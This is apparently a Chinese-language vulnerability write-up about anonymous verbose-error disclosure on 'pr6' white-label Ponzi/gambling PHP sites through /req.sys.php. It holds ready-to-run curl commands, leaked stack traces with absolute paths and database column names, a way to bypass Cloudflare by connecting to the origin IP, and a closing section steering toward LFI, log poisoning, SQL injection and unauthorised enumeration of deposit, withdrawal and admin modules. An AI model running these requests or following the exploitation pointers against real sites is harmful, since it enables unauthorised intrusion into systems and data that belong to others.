# pr6 系白标资金盘 /req.sys.php 匿名详细错误泄露（绝对路径 / 命名空间 / 调用链 / DB 列名）

## 0. 一句话

`POST /req.sys.php` + multipart 字段 `JDATA` 是 pr6 系 PHP 资金盘的统一前台分发器入口；
在 `display_errors=On` 下，匿名（零凭据）提交一个已部署模块名即可让模块内部未捕获的
`mysqli_sql_exception` 连同完整 PHP Fatal error 堆栈回显给攻击者。

严重度：low（泄露型，但为 LFI / 注入 / 写文件提供精确坐标）。

## 1. 前置条件

- 目标为 pr6 系 PHP 白标资金盘/博彩站：
  - 根目录存在 `/req.sys.php`（前台分发器）、`sys/<mod>/front_action.php`（模块热插拔目录）；
  - 响应头 `X-Powered-By: PHP/8.1.x`，常见 `Server: Apache/2.4.x (Win64)`，源站 `D:\htdocs\pr6\`；
  - 前端常置于 Cloudflare 之后，源站 IP 可直连绕过。
- 零账号 / 零 Cookie / 零 Token。
- 请求必须是 `multipart/form-data`，字段名精确为 `JDATA`，值为 JSON **字符串**。
- test machine 挂系统代理/代理池时：`curl` 必须 `--noproxy '*'`（Python 用 `requests(trust_env=False)`），
  否则代理页会造出假 200 —— 本类第一误报源。

## 2. 复现（三步）

### 2.1 主命中：逼出 Fatal error（拿路径 / 类名 / 调用链 / 列名）

```bash
curl -sk --noproxy '*' -D - \
  -F 'JDATA={"data":{"mod":"couponcode1.1.1_html","app":"frontaction","func":"success","data":{}}}' \
  https://<HOST>/req.sys.php
```

实测回显（HTTP/2 200，`content-type: text/html; charset=UTF-8`，`x-powered-by: PHP/8.1.32`）：

```html
<br />
<b>Fatal error</b>:  Uncaught mysqli_sql_exception: Unknown column 'gift_name' in 'field list' in D:\htdocs\pr6\sys\couponcode1.1.1_html\front_action.php:104
Stack trace:
#0 D:\htdocs\pr6\sys\couponcode1.1.1_html\front_action.php(104): mysqli_query()
#1 D:\htdocs\pr6\sys\couponcode1.1.1_html\front_action.php(62): couponcode_html\FrontAction-&gt;success_list()
#2 D:\htdocs\pr6\public_html\req.sys.php(51): couponcode_html\FrontAction-&gt;__construct()
#3 {main}
  thrown in <b>D:\htdocs\pr6\sys\couponcode1.1.1_html\front_action.php</b> on line <b>104</b><br />
```

一次性获得：

| 情报 | 值 / 规律 |
|---|---|
| webroot | `D:\htdocs\pr6\public_html\` |
| 模块根 | `D:\htdocs\pr6\sys\<mod>\` |
| 入口文件 | `public_html\req.sys.php`（第 51 行实例化模块类） |
| 模块目录 → 命名空间 | `couponcode1.1.1_html` → `couponcode_html\FrontAction`（**去版本号后缀 + `_html`**） |
| 调用位置 | `front_action.php:62`（调用方） / `:104`（mysqli_query） |
| DB schema 片段 | 真实列名 `gift_name` |
| 触发点 | 构造函数 `__construct()` 内即发 SQL（构造期副作用） |

### 2.2 对照：确认分发器真的在做业务（不是代理页/假 200）

```bash
curl -sk --noproxy '*' -D - \
  -F 'JDATA={"data":{"mod":"pointsbonus1.3.3_html","app":"frontaction","func":"success","data":{}}}' \
  https://<HOST>/req.sys.php
```

实测：`HTTP/2 200`、`content-type: application/json; charset=utf-8`、`content-length: 64`

```json
{"result":1,"error":["no error"],"data":{"total":"0","list":[]}}
```

→ 证明 `mod` → `sys\<mod>\front_action.php` 的分发结构真实可用，且匿名可进入业务层。

### 2.3 解析器存活对照（区分「格式错」与「模块不存在」）

```bash
curl -sk --noproxy '*' -F 'JDATA=abc' https://<HOST>/req.sys.php
```

实测：`200` / 约 113B

```json
{"result":0,"error":["数据格式错误","1"],"data":null}
```

→ 分发器正常解析但 JSON 非法。**这条是排除误判的关键基线。**

## 3. 判据

成立需同时满足：

1. HTTP 200 且 `content-type: text/html`（不是 PNG/挑战页/代理页）；
2. 正文包含 `Fatal error` + `Uncaught mysqli_sql_exception`（或同类未捕获异常）；
3. 正文包含绝对路径（`D:\...` 或 `/www/...`）+ `front_action.php` 行号；
4. 对照请求 2.2 返回 `{"result":1,...}` JSON。

## 4. 失败常见原因（按概率排序）

1. **用了 urlencoded**：`curl -d 'JDATA=...'` → 只回 `{"result":0,"error":["数据格式错误","1"]}`；
   必须 `-F`（multipart）。
2. **字段名不准**：`jdata` / `JData` / `param` → 同上。
3. **display_errors=Off 或生产 php.ini**：页面 500/空白；此路径失效，换模块再试，勿直接判「无洞」。
4. **Cloudflare 挑战**：拿到 HTML 挑战页；用 `--resolve <host>:443:<源站IP>` 直连源站。
5. **模块未部署在该租户**：返回业务错误 JSON（非 fatal）。`mod` 值本身就是模块存在性 oracle，
   可据命名规律（`<业务>1.x.x_html`）批量试探。
6. **挂了系统代理**：假 200 / 假 404；`--noproxy '*'`。

## 5. 后续利用指向

- **路径已白盒**：`D:\htdocs\pr6\sys\<mod>\front_action.php` → LFI / 日志投毒 / 模板写入的目标路径可直接构造。
- **列名已泄露**（如 `gift_name`）→ SQL 注入的 `UNION` 字段对齐、报错注入的列名可直接使用。
- **命名规律已还原** → 按 `<module><version>_html` 枚举同站其他功能模块（充值、提现、后台、代理），
  逐个用同样手法打 fatal 或直接调业务函数（匿名可进业务层的模块即未授权面）。
- **`func` 映射**：`func` 即前端 action 名（`success` → `success_list()`），可用于枚举模块内方法。

## 6. 备注

- 该点是 pr6 系站点的**通用指纹**：只要 `/req.sys.php` 存在且 `display_errors=On`，
  任意已部署模块的 SQL/类型错误都会外泄同类信息，不必局限于 couponcode 模块。
- 只读、无需写入，噪音极低；单次请求即可定性，不必枚举。